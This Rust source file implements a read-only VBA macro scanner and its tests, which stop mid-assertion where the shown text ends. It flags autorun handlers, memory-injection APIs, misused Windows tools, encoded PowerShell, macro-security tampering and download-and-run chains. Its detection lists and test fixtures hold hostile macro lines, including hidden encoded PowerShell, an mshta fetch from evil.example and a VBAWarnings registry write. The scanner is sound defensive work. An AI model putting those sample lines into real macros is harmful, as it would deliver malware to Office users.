//! Reads VBA, the language of Office macros, and says what a reviewer should look at. It only ever reads.
//! A macro always goes to a person, so most findings explain. The few that block are things an ordinary
//! macro has no reason to do.
use crate::intake::{Finding, Severity};
use std::{
    cell::OnceCell,
    collections::{HashMap, HashSet},
};

pub mod summary;

/// These rules, so anyone can tell when they've changed.
pub const RULES: &str = include_str!("macros.rs");

/// How much of a line to look through for a name as its author wrote it. VBA's own lines are far shorter.
const START: usize = 8192;

#[derive(Debug, Clone, PartialEq)]
enum Token {
    /// Lowercase. VBA doesn't care about case.
    Word(String),
    Text(String),
    Mark(char),
}
/// What's between a token and the one before it. A dot after a blank starts a value of its own inside With: `Shell .Path`
/// isn't `shell.Path`.
#[derive(Debug, Clone, Copy, PartialEq)]
enum Gap {
    None,
    Blank,
    /// The line went on after " _". People also put the dot of `x.y` there.
    NewLine,
}
/// One statement line, after joining lines that end in " _".
struct Line {
    number: u32,
    tokens: Vec<Token>,
    /// One for each token.
    gaps: Vec<Gap>,
    /// As it was written, for showing a name the way its author did.
    text: String,
    /// The start of that in lowercase, made once. Otherwise every name in a line would read the whole line again.
    lower: OnceCell<String>,
}
impl Line {
    fn written(&self, name: &str) -> String {
        let start = &self.text[..self.text.floor_char_boundary(START)];
        let lower = self.lower.get_or_init(|| start.to_ascii_lowercase());
        let found = lower
            .find(name)
            .and_then(|at| start.get(at..at + name.len()));
        found.unwrap_or(name).to_owned()
    }
    /// Whether the dot or "!" at `i` starts a value, instead of belonging to the word before it.
    fn begins_value(&self, i: usize) -> bool {
        matches!(self.tokens.get(i), Some(Token::Mark('.' | '!'))) && self.gaps[i] != Gap::None
    }
    fn words(&self) -> impl Iterator<Item = &str> {
        self.tokens.iter().filter_map(|t| match t {
            Token::Word(w) => Some(w.as_str()),
            _ => None,
        })
    }
    fn word(&self, i: usize) -> Option<&str> {
        match self.tokens.get(i) {
            Some(Token::Word(w)) => Some(w),
            _ => None,
        }
    }
    /// The name after `New` at `i`, such as "outlook.application".
    fn made(&self, i: usize) -> Option<String> {
        if self.word(i) != Some("new") {
            return None;
        }
        let mut name = self.word(i + 1)?.to_owned();
        for n in [i + 2, i + 4] {
            let Some(next) = self.word(n + 1) else { break };
            if self.tokens[n] != Token::Mark('.') {
                break;
            }
            name = name + "." + next;
        }
        Some(name)
    }
    fn after_all<'a>(&'a self, word: &'a str) -> impl Iterator<Item = &'a Token> + 'a {
        self.tokens
            .iter()
            .enumerate()
            .filter(move |(_, t)| matches!(t, Token::Word(w) if w == word))
            .filter_map(|(at, _)| {
                self.tokens[at + 1..]
                    .iter()
                    .find(|t| **t != Token::Mark('('))
            })
    }
    /// Text in this line, lowercase, with pieces such as "pow" & "ershell" put back together.
    fn texts(&self) -> Vec<String> {
        let texts = self.quoted(false);
        texts.iter().map(|t| t.to_lowercase()).collect()
    }
    /// `beside` joins only pieces with nothing but & or + between them, so Format(x, "mm") & ".pdf" stays apart.
    fn quoted(&self, beside: bool) -> Vec<String> {
        let (mut out, mut joining): (Vec<String>, bool) = (vec![], false);
        for (at, token) in self.tokens.iter().enumerate() {
            joining = match token {
                Token::Text(t) => {
                    match out.last_mut().filter(|_| joining) {
                        Some(last) => last.push_str(t),
                        None => out.push(t.clone()),
                    }
                    false
                }
                Token::Mark('&' | '+') => {
                    let text = at > 0 && self.ends_with_literal(at - 1);
                    text || (!beside && !out.is_empty())
                }
                Token::Mark('(') => joining,
                _ => false,
            };
        }
        out
    }
    /// True when tokens ending at `end` are a string literal or parenthesized literal concatenation
    /// (never a function call like `Format(x, "mm")`). Bounded to 64 tokens so unmatched parens stay O(1).
    fn ends_with_literal(&self, end: usize) -> bool {
        if matches!(self.tokens[end], Token::Text(_)) {
            return true;
        }
        if self.tokens[end] != Token::Mark(')') {
            return false;
        }
        let mut depth = 0usize;
        let mut saw_text = false;
        let floor = end.saturating_sub(64);
        for idx in (floor..=end).rev() {
            match &self.tokens[idx] {
                Token::Mark(')') => {
                    depth += 1;
                    if depth > 32 {
                        return false;
                    }
                }
                Token::Mark('(') => {
                    depth = depth.saturating_sub(1);
                    if depth == 0 {
                        let preceded_by_word =
                            idx > 0 && matches!(self.tokens[idx - 1], Token::Word(_));
                        return saw_text && !preceded_by_word;
                    }
                }
                Token::Text(_) => saw_text = true,
                Token::Mark('&' | '+') => {}
                _ => return false,
            }
        }
        false
    }
}
fn lines(source: &str) -> Vec<Line> {
    let mut out: Vec<Line> = vec![];
    let mut open = false;
    for (at, text) in source.lines().enumerate() {
        let number = u32::try_from(at + 1).unwrap_or(u32::MAX);
        let trimmed = text.trim_end();
        let more = trimmed.ends_with(" _") || trimmed.ends_with("\t_") || trimmed == "_";
        let code = if more {
            &trimmed[..trimmed.len() - 1]
        } else {
            trimmed
        };
        let mut read = tokens(code);
        match out.last_mut().filter(|_| open) {
            Some(last) => {
                if let Some(first) = read.gaps.first_mut() {
                    *first = Gap::NewLine;
                }
                last.tokens.extend(read.tokens);
                last.gaps.extend(read.gaps);
                if last.text.len() < 4096 {
                    last.text.push(' ');
                    last.text.push_str(code);
                }
            }
            None => out.push(Line {
                number,
                tokens: read.tokens,
                gaps: read.gaps,
                text: code.to_owned(),
                lower: OnceCell::new(),
            }),
        }
        // A comment can be continued too, but nothing in it runs.
        open = more && read.comment.is_none();
    }
    out
}
/// One line, before any are joined.
#[derive(Default, Debug)]
struct Read {
    tokens: Vec<Token>,
    gaps: Vec<Gap>,
    comment: Option<String>,
}
impl Read {
    fn add(&mut self, token: Token, blank: bool) {
        self.tokens.push(token);
        self.gaps.push(if blank { Gap::Blank } else { Gap::None });
    }
}
/// The tokens of one line, and the comment at the end of it.
///
/// Square brackets hold a name, which can have an apostrophe or a quotation mark in it: `['Data Sheet'!A1]`. Neither one starts
/// a comment or text that goes on after the bracket. Where it isn't clear which bracket ends the name, this reads the line in
/// each way, one after the other, so that nothing in it can hide from the rules.
fn tokens(code: &str) -> Read {
    let plain = scan(code, Brackets::Nothing);
    if !code.contains('[') || !code.contains(['\'', '"']) {
        return plain;
    }
    let mut names = scan(code, Brackets::AfterText);
    let first = scan(code, Brackets::First);
    if first.tokens != names.tokens {
        names.add(Token::Mark(':'), false);
        names.tokens.extend(first.tokens);
        names.gaps.extend(first.gaps);
    }
    // Usually the same up to an apostrophe, where the plain reading stops.
    if !names.tokens.starts_with(&plain.tokens) {
        names.add(Token::Mark(':'), false);
        names.tokens.extend(plain.tokens);
        names.gaps.extend(plain.gaps);
    }
    names
}
/// What ends a name in square brackets.
#[derive(Clone, Copy, PartialEq)]
enum Brackets {
    /// They mean nothing.
    Nothing,
    /// The first "]".
    First,
    /// The first "]" that isn't in quotation marks, or else the first one.
    AfterText,
    /// This is what's inside them.
    Inside,
}
/// Where the name that starts at the beginning of `rest` ends.
fn closes(rest: &str, how: Brackets) -> Option<usize> {
    let first = rest.find(']')?;
    if how == Brackets::First {
        return Some(first);
    }
    // A line in VBA is never longer than this.
    let (mut text, near) = (false, &rest[..rest.floor_char_boundary(1023)]);
    let outside = near.bytes().position(|b| {
        text ^= b == b'"';
        b == b']' && !text
    });
    Some(outside.unwrap_or(first))
}
fn scan(code: &str, brackets: Brackets) -> Read {
    let mut out = Read::default();
    let (mut at, mut blank) = (0, false);
    // Without one of these left, there's nothing to look for.
    let last = code.rfind(']').unwrap_or(0);
    while let Some(c) = code[at..].chars().next() {
        let start = at;
        at += c.len_utf8();
        match c {
            '\'' if brackets != Brackets::Inside => {
                out.comment = Some(code[at..].to_owned());
                return out;
            }
            '[' if last >= at && matches!(brackets, Brackets::First | Brackets::AfterText) => {
                out.add(Token::Mark('['), blank);
                if let Some(end) = closes(&code[at..], brackets) {
                    let name = scan(&code[at..at + end], Brackets::Inside);
                    out.tokens.extend(name.tokens);
                    out.gaps.extend(name.gaps);
                    at += end;
                }
            }
            '"' => {
                let mut text = String::new();
                while let Some(c) = code[at..].chars().next() {
                    at += c.len_utf8();
                    // Two quotes are one quote inside the text.
                    if c == '"' {
                        if !code[at..].starts_with('"') {
                            break;
                        }
                        at += 1;
                    }
                    text.push(c);
                }
                out.add(Token::Text(text), blank);
            }
            c if c.is_alphanumeric() || c == '_' => {
                let rest = &code[start..];
                let end = rest.find(|c: char| !c.is_alphanumeric() && c != '_');
                let word = &rest[..end.unwrap_or(rest.len())];
                at = start + word.len();
                let word: String = word.chars().flat_map(char::to_lowercase).collect();
                // Chr$ and Environ$ are the same as Chr and Environ.
                if code[at..].starts_with('$') {
                    at += 1;
                }
                let first = matches!(out.tokens.last(), None | Some(Token::Mark(':')));
                if word == "rem" && first && brackets != Brackets::Inside {
                    out.comment = Some(code[at..].to_owned());
                    return out;
                }
                out.add(Token::Word(word), blank);
            }
            c if c.is_whitespace() => {
                blank = true;
                continue;
            }
            c => out.add(Token::Mark(c), blank),
        }
        blank = false;
    }
    out
}

/// Office runs these by name. The ones after an underscore belong to an object, such as Workbook_Open.
const AUTORUN: [&str; 26] = [
    "autoexec",
    "autoopen",
    "autoclose",
    "autonew",
    "autoexit",
    "auto_open",
    "auto_close",
    "auto_activate",
    "auto_deactivate",
    "auto_add",
    "auto_remove",
    "document_open",
    "document_new",
    "document_close",
    "document_beforeclose",
    "document_contentcontrolonenter",
    "workbook_open",
    "workbook_activate",
    "workbook_beforeclose",
    "workbook_beforesave",
    "workbook_addininstall",
    "workbook_windowactivate",
    "worksheet_activate",
    "worksheet_calculate",
    "onslideshowpagechange",
    "app_presentationopen",
];
/// Events that controls fire while a page is drawn, with nobody clicking anything.
const DRAWN: [&str; 12] = [
    "_painted",
    "_layout",
    "_gotfocus",
    "_resize",
    // A browser on a sheet or form.
    "_beforenavigate2",
    "_documentcomplete",
    "_downloadbegin",
    "_downloadcomplete",
    "_navigatecomplete2",
    "_navigateerror",
    "_progresschange",
    "_statustextchange",
];
const DOWNLOADS: [&str; 7] = [
    "msxml2.xmlhttp",
    "msxml2.serverxmlhttp",
    "microsoft.xmlhttp",
    "winhttp.winhttprequest",
    "internetexplorer.application",
    "http://",
    "https://",
];
const INJECTION: [&str; 13] = [
    "virtualalloc",
    "virtualallocex",
    "virtualprotect",
    "writeprocessmemory",
    "createremotethread",
    "queueuserapc",
    "ntmapviewofsection",
    "createthread",
    "ntallocatevirtualmemory",
    "ntprotectvirtualmemory",
    "ntwritevirtualmemory",
    "ntcreatethreadex",
    "rtlcreateuserthread",
];
const MISUSED: [&str; 9] = [
    "mshta",
    "regsvr32",
    "rundll32",
    "certutil",
    "bitsadmin",
    "wmic",
    "installutil",
    "msbuild",
    "cmstp",
];

/// Keeps each finding once, with the first line and how many times it was seen.
/// When full, higher-severity findings evict lower-severity ones so padding can't hide blocks.
#[derive(Default)]
struct Found {
    items: Vec<(Finding, usize)>,
    /// Where each one is in the list, by its rule and what it says.
    places: HashMap<(String, String), usize>,
    dropped: usize,
}
impl Found {
    fn add(&mut self, rule: &str, severity: Severity, detail: impl Into<String>, line: u32) {
        let detail: String = detail.into().chars().take(300).collect();
        let key = (rule.to_owned(), detail.clone());
        if let Some(at) = self.places.get(&key) {
            self.items[*at].1 += 1;
            return;
        }
        let item = (
            Finding {
                rule: rule.into(),
                severity,
                detail,
                line: Some(line),
            },
            1,
        );
        if self.items.len() < 500 {
            self.places.insert(key, self.items.len());
            self.items.push(item);
            return;
        }
        let lowest = self
            .items
            .iter()
            .enumerate()
            .rev()
            .min_by_key(|(_, (f, _))| f.severity);
        if let Some((at, (existing, _))) = lowest {
            if severity > existing.severity {
                self.places
                    .remove(&(existing.rule.clone(), existing.detail.clone()));
                self.places.insert(key, at);
                self.items[at] = item;
            }
        }
        self.dropped = self.dropped.saturating_add(1);
    }
}
/// Whether `name` appears as a word of its own, or as a program such as `C:\x\name.exe`.
fn names(text: &str, name: &str) -> bool {
    text.match_indices(name).any(|(at, _)| {
        let edge = |c: Option<char>| c.is_none_or(|c| !c.is_alphanumeric() && c != '_');
        edge(text[..at].chars().next_back()) && edge(text[at + name.len()..].chars().next())
    })
}
/// A formula such as `=cmd|'/c calc'!A0`, which asks another program for something and can start it. `text` is lowercase.
fn starts_by_formula(text: &str) -> bool {
    let text = text.trim_start();
    let asked = text
        .split_once('|')
        .filter(|_| text.starts_with(['=', '+', '-', '@']));
    asked.is_some_and(|(before, rest)| {
        let program = before.rsplit(['=', '+', '-', '@', '&', '(', ',']).next();
        let program = program.unwrap_or_default().trim_matches(['\'', ' ']);
        let named = |c: char| c.is_alphanumeric() || "_.:\\/ ".contains(c);
        !program.is_empty() && program.chars().all(named) && rest.contains('!')
    })
}
/// What a program or library made with `New` is for. CreateObject has the same ones in quotation marks.
fn made(name: &str) -> Option<(&'static str, &'static str)> {
    let name = name.trim_end_matches(|c: char| c.is_ascii_digit());
    let last = name.rsplit('.').next().unwrap_or(name);
    Some(match (name, last) {
        ("outlook.application", _) => ("macro-email", "Uses Outlook, so it may send email"),
        ("shell32.shell", _) | (_, "wshshell") => {
            ("macro-runs-program", "Can start other programs")
        }
        (
            _,
            "xmlhttp"
            | "serverxmlhttp"
            | "freethreadedxmlhttp"
            | "winhttprequest"
            | "internetexplorer",
        ) => ("network-command", "Uses the internet"),
        (_, "filesystemobject") => ("macro-files", "Reads or changes files"),
        _ => return None,
    })
}
fn encoded(text: &str) -> bool {
    // Not always a word of its own: "cmd /cpowershell" works too.
    (text.contains("powershell") || names(text, "pwsh"))
        && text.split_whitespace().any(|w| {
            let w = w.trim_matches(['"', '\'']);
            let w = w.split_once(':').map_or(w, |(flag, _)| flag);
            let Some(flag) = w.strip_prefix(['-', '/', '\u{2013}', '\u{2014}', '\u{2015}']) else {
                return false;
            };
            matches!(flag, "e" | "ec")
                || (flag.len() >= 2 && "encodedcommand".starts_with(flag))
                || (flag.len() >= 8 && "encodedarguments".starts_with(flag))
        })
}

/// Only the parts of a listing that could hold an address: text in quotation marks, and links in comments.
/// Elsewhere `message.To` and `Me.Hide` look like websites. Every line stays on its own line.
pub fn spoken(source: &str) -> String {
    let mut out: Vec<String> = source.lines().map(comment_text).collect();
    for line in lines(source) {
        // CreateObject("Outlook.Application") names a program, not a website.
        let programs: HashSet<&str> = ["createobject", "getobject"]
            .iter()
            .flat_map(|w| line.after_all(w))
            .filter_map(|t| match t {
                Token::Text(t) if !t.contains(['/', ':', '\\']) => Some(t.as_str()),
                _ => None,
            })
            .collect();
        for text in line.quoted(true) {
            if !programs.contains(&text.as_str()) {
                if let Some(at) = out.get_mut((line.number as usize).saturating_sub(1)) {
                    *at += &format!(" \"{text}\"");
                }
            }
        }
    }
    out.join("\n")
}
fn comment_text(line: &str) -> String {
    let comment = tokens(line).comment;
    let quoted = comment.iter().flat_map(|c| c.split('"').skip(1).step_by(2));
    // After any apostrophe, even one in a name. Nothing that could be a link is left out because of how a line is read.
    let after = match line.contains("://") {
        true => scan(line, Brackets::Nothing).comment,
        false => None,
    };
    let links = after.iter().flat_map(|c| c.split_whitespace());
    let links = links.filter(|w| w.contains("://"));
    quoted.chain(links).collect::<Vec<_>>().join(" ")
}

/// What a reviewer should look at, worst first. `source` is the listing they see, so line numbers match.
pub fn review(source: &str) -> Vec<Finding> {
    use Severity::{High, Low, Medium};
    let mut found = Found::default();
    let (mut download, mut run, mut save) = (None, None, None);
    let mut spelled = (0_usize, 0);
    for line in lines(source) {
        let at = line.number;
        let said: HashSet<&str> = line.words().collect();
        for word in ["sub", "function"] {
            for token in line.after_all(word) {
                let Token::Word(name) = token else {
                    continue;
                };
                if AUTORUN.contains(&name.as_str()) || DRAWN.iter().any(|d| name.ends_with(d)) {
                    found.add(
                        "macro-autorun",
                        Medium,
                        format!(
                            "Can run by itself, without anyone choosing it: {}",
                            line.written(name)
                        ),
                        at,
                    );
                }
            }
        }
        if said.contains("declare") {
            let library = line.after_all("lib").find_map(|t| match t {
                Token::Text(t) => Some(t.as_str()),
                _ => None,
            });
            found.add(
                "macro-windows-api",
                Medium,
                format!(
                    "Calls Windows directly, through {}",
                    library.unwrap_or("a library")
                ),
                at,
            );
        }
        let called = |names: &[&str]| {
            line.tokens.iter().any(|token| match token {
                // Words are already lowercased during tokenization.
                Token::Word(w) => {
                    let w = w.strip_suffix(['a', 'w']).unwrap_or(w);
                    names.contains(&w)
                }
                // Declare gives the real name in quotation marks after Alias.
                Token::Text(t) => {
                    let w = t.to_lowercase();
                    let w = w.strip_suffix(['a', 'w']).unwrap_or(&w);
                    names.contains(&w)
                }
                Token::Mark(_) => false,
            })
        };
        if called(&INJECTION) {
            found.add(
                "native-injection",
                High,
                "Uses Windows functions for putting code into memory",
                at,
            );
        }
        if called(&["shellexecute", "shellexecuteex", "createprocess", "winexec"]) {
            run.get_or_insert(at);
            found.add("macro-runs-program", Medium, "Starts another program", at);
        }
        if called(&["urldownloadtofile", "urldownloadtocachefile"]) {
            download.get_or_insert(at);
            save.get_or_insert(at);
            found.add("network-command", Medium, "Downloads a file", at);
        }
        for text in line.texts() {
            if text.contains("wscript.shell") || text.contains("shell.application") {
                run.get_or_insert(at);
                found.add("macro-runs-program", Medium, "Can start other programs", at);
            }
            if encoded(&text) {
                found.add(
                    "encoded-command",
                    High,
                    "Starts PowerShell with a hidden command",
                    at,
                );
            } else if names(&text, "powershell") || names(&text, "pwsh") {
                run.get_or_insert(at);
                found.add("child-powershell", Medium, "Mentions PowerShell", at);
            }
            for tool in MISUSED {
                if names(&text, tool) {
                    found.add(
                        "system-tool-abuse",
                        High,
                        format!("Uses {tool}, which is often misused to load malware"),
                        at,
                    );
                }
            }
            let mut words = text.split_whitespace();
            let first = words.next().map(|w| w.trim_matches(['"', '\'']));
            let has_args = words.next().is_some();
            if [
                ("cmd", "cmd.exe"),
                ("cscript", "cscript.exe"),
                ("wscript", "wscript.exe"),
                ("schtasks", "schtasks.exe"),
            ]
            .iter()
            .any(|(t, exe)| names(&text, exe) || (has_args && first == Some(*t)))
            {
                run.get_or_insert(at);
                found.add("macro-runs-program", Medium, "Starts a Windows command", at);
            }
            if DOWNLOADS.iter().any(|d| text.contains(d)) {
                download.get_or_insert(at);
                found.add("network-command", Medium, "Uses the internet", at);
            }
            if text.contains("winmgmts") || text.contains("win32_process") {
                run.get_or_insert(at);
                found.add(
                    "macro-wmi",
                    Medium,
                    "Uses WMI, which can start programs and change Windows",
                    at,
                );
            }
            if ["mimikatz", "sekurlsa", "lsass"]
                .iter()
                .any(|t| text.contains(t))
            {
                found.add(
                    "credential-theft",
                    High,
                    "Refers to password-stealing tools",
                    at,
                );
            }
            if [
                "accessvbom",
                "vbawarnings",
                "\\trusted locations",
                "disableinternetfilesinpv",
                "disableattachmentsinpv",
                "disableunsafelocationsinpv",
                "blockcontentexecutionfrominternet",
            ]
            .iter()
            .any(|t| text.contains(t))
                || names(&text, "vbaoff")
            {
                found.add(
                    "macro-security-tamper",
                    High,
                    "Changes Office\u{2019}s own macro security settings",
                    at,
                );
            }
            if starts_by_formula(&text) {
                found.add(
                    "macro-runs-program",
                    Medium,
                    "Has a formula that can start another program",
                    at,
                );
            }
            if text.contains("adodb.stream") {
                save.get_or_insert(at);
            }
            if text.contains("scripting.filesystemobject") {
                found.add("macro-files", Medium, "Reads or changes files", at);
            }
            if text.contains("outlook.application") {
                found.add(
                    "macro-email",
                    Medium,
                    "Uses Outlook, so it may send email",
                    at,
                );
            }
            if text.len() >= 200 && !text.contains(' ') {
                found.add(
                    "macro-hidden-text",
                    Medium,
                    "Has a long block of unreadable text",
                    at,
                );
            }
        }
        // Shell on its own is a command. x.Shell is something else's property, and Dim shell only names one.
        let shell = line.tokens.iter().enumerate().any(|(i, t)| {
            let before = |n: usize| i.checked_sub(n).and_then(|at| line.tokens.get(at));
            let (last, next) = (before(1), line.tokens.get(i + 1));
            let word = |t: Option<&Token>, words: &[&str]| matches!(t, Some(Token::Word(w)) if words.contains(&w.as_str()));
            let part_of_another = last == Some(&Token::Mark('.')) && !word(before(2), &["vba", "interaction"]);
            let named = word(last, &["dim", "static", "private", "public"]);
            // In a With, `Shell .Path` starts what .Path says.
            let member = matches!(next, Some(Token::Mark('.'))) && !line.begins_value(i + 1);
            matches!(t, Token::Word(w) if w == "shell")
                && !matches!(next, Some(Token::Mark('=')))
                && !member
                && !part_of_another
                && !named
        });
        if shell {
            run.get_or_insert(at);
            found.add("macro-runs-program", Medium, "Starts another program", at);
        }
        for (i, _) in line.tokens.iter().enumerate() {
            if let Some((rule, detail)) = line.made(i).and_then(|name| made(&name)) {
                found.add(rule, Medium, detail, at);
            }
        }
        for (words, rule, detail) in [
            (
                &[
                    "savetofile",
                    "createtextfile",
                    "filecopy",
                    "copyfile",
                    "movefile",
                    "exportasfixedformat",
                    "saveas",
                    "saveas2",
                    "savecopyas",
                    "mkdir",
                    "createfolder",
                ][..],
                "macro-files",
                "Creates or copies files",
            ),
            (
                &["kill", "deletefile", "deletefolder", "rmdir"][..],
                "macro-files",
                "Deletes files",
            ),
            (
                &["regwrite", "regdelete", "savesetting", "deletesetting"][..],
                "macro-registry",
                "Changes Windows settings",
            ),
            (
                &[
                    "vbproject",
                    "vbcomponents",
                    "codemodule",
                    "addfromstring",
                    "organizercopy",
                ][..],
                "macro-changes-macros",
                "Reads or changes macro code, which macro viruses do to spread",
            ),
            (
                &["callbyname", "executeexcel4macro", "strreverse"][..],
                "macro-dynamic-code",
                "Works out what to run, or hides text, so it\u{2019}s harder to read",
            ),
            (
                &["sendkeys"][..],
                "macro-sendkeys",
                "Presses keys as if someone were typing",
            ),
            (&["followhyperlink"][..], "network-command", "Opens a link"),
            (
                &["navigate", "navigate2", "webservice"][..],
                "network-command",
                "Opens a web address",
            ),
            (
                &["ddeinitiate", "ddeexecute", "activatemicrosoftapp"][..],
                "macro-runs-program",
                "Can start other programs",
            ),
            (
                &["privateprofilestring", "profilestring"][..],
                "macro-registry",
                "Reads or changes settings in Windows or in a file",
            ),
            (
                &[
                    "ontime",
                    "oncalculate",
                    "ondata",
                    "onentry",
                    "onsheetactivate",
                    "onsheetdeactivate",
                    "ondoubleclick",
                    "setlinkondata",
                ][..],
                "macro-autorun",
                "Sets a macro to run by itself, later or when something happens",
            ),
        ] {
            if let Some(word) = words.iter().find(|w| said.contains(*w)) {
                if ["savetofile", "createtextfile"].contains(word) {
                    save.get_or_insert(at);
                }
                found.add(rule, Medium, detail, at);
            }
        }
        if said.contains("open")
            && said.contains("for")
            && (said.contains("output") || said.contains("append") || said.contains("binary"))
        {
            save.get_or_insert(at);
            found.add("macro-files", Medium, "Creates or changes a file", at);
        }
        if said.contains("createobject") || said.contains("getobject") {
            for text in line.texts() {
                let trimmed = text.trim_start();
                if trimmed.starts_with("new:") || trimmed.starts_with("script:") {
                    found.add(
                        "macro-dynamic-code",
                        Medium,
                        "Uses another program, named by its ID or by an address",
                        at,
                    );
                }
            }
        }
        for word in ["createobject", "getobject"] {
            // CreateObject("Scripting.Dictionary") can be read. CreateObject(x) can't.
            for token in line.after_all(word) {
                if matches!(token, Token::Word(_)) {
                    found.add(
                        "macro-dynamic-code",
                        Medium,
                        "Uses another program, but works out which one as it runs",
                        at,
                    );
                }
            }
        }
        let letters = line
            .words()
            .filter(|w| ["chr", "chrw", "chrb"].contains(w))
            .count();
        if letters > 0 {
            if spelled.0 == 0 {
                spelled.1 = at;
            }
            spelled.0 += letters;
        }
        if said.contains("adodb") && said.contains("connection") {
            found.add("macro-database", Low, "Connects to a database", at);
        }
    }
    if spelled.0 >= 20 {
        found.add(
            "macro-hidden-text",
            Medium,
            format!(
                "Spells out text one character at a time, {} times",
                spelled.0
            ),
            spelled.1,
        );
    }
    if let (Some(at), Some(_), Some(_)) = (download, run, save) {
        found.add(
            "macro-download-and-run",
            High,
            "Downloads something, saves it and starts a program, so nobody can check what will really run",
            at,
        );
    }
    finish(found)
}
/// Worst first, so padding a macro with small findings can't push a serious one off the end.
fn finish(found: Found) -> Vec<Finding> {
    let mut all: Vec<_> = found
        .items
        .into_iter()
        .map(|(mut f, times)| {
            if times > 1 {
                f.detail = format!("{} ({times} times)", f.detail);
            }
            f
        })
        .collect();
    all.sort_by_key(|f| std::cmp::Reverse(f.severity));
    let extra = all.len().saturating_sub(150).saturating_add(found.dropped);
    if extra > 0 {
        all.truncate(150);
        all.push(Finding {
            rule: "more-findings".into(),
            severity: Severity::Medium,
            detail: format!("There are {extra} more things to review than fit in this list"),
            line: None,
        });
    }
    all
}

#[cfg(test)]
mod tests {
    use super::*;
    fn found(source: &str) -> Vec<(String, Severity, u32)> {
        review(source)
            .into_iter()
            .map(|f| (f.rule, f.severity, f.line.unwrap_or(0)))
            .collect()
    }
    fn blocks(source: &str) -> bool {
        review(source).iter().any(|f| f.severity == Severity::High)
    }
    #[test]
    fn an_ordinary_macro_has_nothing_to_explain() {
        let source = "Option Explicit\n' Shell \"cmd.exe\" would start a program\nSub Tidy()\n    Dim c As Range\n    For Each c In Selection\n        c.Value = Trim(c.Value) ' powershell\n    Next c\n    Rem Kill \"x\"\n    MsgBox \"Done\"\nEnd Sub\n";
        assert_eq!(found(source), []);
    }
    #[test]
    fn it_says_what_runs_by_itself_and_where() {
        let source = "\nPrivate Sub Workbook_Open()\nEnd Sub\nSub Frame1_Layout()\nEnd Sub\nSub Workbook_Opening()\nEnd Sub";
        let lines: Vec<_> = found(source)
            .into_iter()
            .map(|f| {
                assert_eq!(f.0, "macro-autorun");
                f.2
            })
            .collect();
        assert_eq!(lines, [2, 4]);
    }
    #[test]
    fn starting_a_program_is_explained_but_doesnt_block_alone() {
        for source in [
            "Shell \"notepad.exe\", vbNormalFocus",
            "x = Shell(path)",
            "VBA.Shell path",
            "Set s = CreateObject(\"WScript.Shell\")",
            "Set s = CreateObject(\"WScr\" & \"ipt.Sh\" + \"ell\")",
            "s.Run \"cmd.exe /c dir\"",
            "GetObject(\"winmgmts:\\\\.\\root\\cimv2\")",
        ] {
            let found = found(source);
            assert!(!found.is_empty(), "{source}");
            assert!(!blocks(source), "{source}");
        }
        assert_eq!(found("x = thing.Shell"), []);
        // Naming something "shell" starts nothing, but a command after it on the same line does.
        assert_eq!(found("Dim shell As Object"), []);
        assert!(!found("Dim a: Shell p").is_empty());
        assert!(!found("Dim shell: Shell p").is_empty());
        assert_eq!(found("shell = 1"), []);
    }
    #[test]
    fn things_no_ordinary_macro_does_are_blocked() {
        for source in [
            "Declare PtrSafe Function VirtualAlloc Lib \"kernel32\" (ByVal a As LongPtr) As LongPtr",
            "Declare Function Harmless Lib \"kernel32\" Alias \"WriteProcessMemory\" (x) As Long",
            "Shell \"powershell -nop -w hidden -enc SQBFAFgA\"",
            "s = \"power\" & \"shell -e SQBF\"",
            "Shell \"mshta http://x.example/a.hta\"",
            "Shell \"C:\\Windows\\System32\\regsvr32.exe /s x\"",
            "w.RegWrite \"HKCU\\Software\\Microsoft\\Office\\16.0\\Excel\\Security\\VBAWarnings\", 1",
        ] {
            assert!(blocks(source), "{source}");
        }
        // A word that only contains the name isn't the tool.
        assert!(!blocks("MsgBox \"wmicro\""));
    }
    #[test]
    fn downloading_saving_and_running_together_is_blocked() {
        let parts = [
            "Set h = CreateObject(\"MSXML2.XMLHTTP\")",
            "s.SaveToFile p, 2",
            "Shell p",
        ];
        assert!(blocks(&parts.join("\n")));
        for missing in 0..3 {
            let mut some = parts.to_vec();
            some.remove(missing);
            assert!(!blocks(&some.join("\n")), "without {}", parts[missing]);
        }
    }
    #[test]
    fn lines_that_continue_are_read_as_one() {
        let source = "x = 1\nShell _\n    \"power\" & _\n    \"shell -enc AAAA\"\n";
        let high: Vec<_> = review(source)
            .into_iter()
            .filter(|f| f.severity == Severity::High)
            .map(|f| f.line)
            .collect();
        assert_eq!(high, [Some(2)]);
    }
    #[test]
    fn hidden_text_and_unknown_objects_are_pointed_out() {
        let spelled = format!("x = {}", vec!["Chr(65)"; 25].join(" & "));
        assert_eq!(found(&spelled)[0].0, "macro-hidden-text");
        assert_eq!(
            found("Set o = CreateObject(name)")[0].0,
            "macro-dynamic-code"
        );
        assert_eq!(found("Set o = CreateObject(\"Scripting.Dictionary\")"), []);
    }
    #[test]
    fn serious_findings_survive_padding() {
        let mut source = String::new();
        for i in 0..600 {
            source.push_str(&format!(
                "Declare Function f{i} Lib \"lib{i}\" () As Long\n"
            ));
        }
        source.push_str("Shell \"mshta x\"\n");
        let all = review(&source);
        assert_eq!(all.len(), 151);
        assert_eq!(all[0].severity, Severity::High);
        assert_eq!(all[0].rule, "system-tool-abuse");
        // 600 Declare + 1 Shell (Medium) + 1 mshta (High) = 602 unique findings; 150 shown, 452 more.
        assert_eq!(
            all.last().unwrap().detail,
            "There are 452 more things to review than fit in this list"
        );
    }
    #[test]
    fn pwsh_and_variant_encoded_flags_are_blocked() {
        for source in [
            "Shell \"pwsh -enc SQBFAFgA\"",
            "Shell \"C:\\Program Files\\PowerShell\\7\\pwsh.exe /ec SQBFAFgA\"",
            "Shell \"powershell -e:SQBFAFgA\"",
            "Shell \"powershell \u{2013}enc SQBFAFgA\"",
            "Shell \"powershell /EncodedCommand SQBFAFgA\"",
            "Shell \"powershell \"\"-enc\"\" SQBFAFgA\"",
            "Shell \"powershell '-e:SQBFAFgA'\"",
            "Shell \"power\" & (\"shell -enc SQBFAFgA\")",
        ] {
            assert!(blocks(source), "{source}");
        }
        for safe in [
            "Shell \"pwsh -File build.ps1\"",
            "Shell \"powershell -ExecutionPolicy Bypass -File build.ps1\"",
            "MsgBox \"powershell -end\"",
        ] {
            assert!(!blocks(safe), "{safe}");
        }
    }
    #[test]
    fn obfuscated_concatenation_colons_monikers_and_ntdll_apis_are_caught() {
        assert!(blocks("Shell \"msh\" & (\"ta http://evil.example/a.hta\")"));
        assert!(blocks(
            "Declare PtrSafe Function NtAllocateVirtualMemory Lib \"ntdll\" () As Long"
        ));
        assert!(found("Sub Safe(): End Sub: Sub AutoOpen()")
